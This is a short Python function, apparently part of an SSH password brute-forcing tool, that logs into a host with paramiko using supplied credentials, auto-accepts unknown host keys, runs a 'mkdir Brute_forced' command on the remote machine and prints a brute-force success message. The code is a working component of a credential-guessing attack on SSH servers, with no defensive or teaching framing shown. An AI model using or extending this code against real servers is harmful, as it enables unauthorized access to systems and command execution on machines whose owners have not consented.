import paramiko

def server(host, username, password):
    server = paramiko.SSHClient()
    server.set_missing_host_key_policy(paramiko.AutoAddPolicy)
    server.connect(host, username=username, password=password)
    server.exec_command("mkdir Brute_forced")
    print("----Brute force success-----")
    print(f"---|{username} server is connected...|---")
    return True





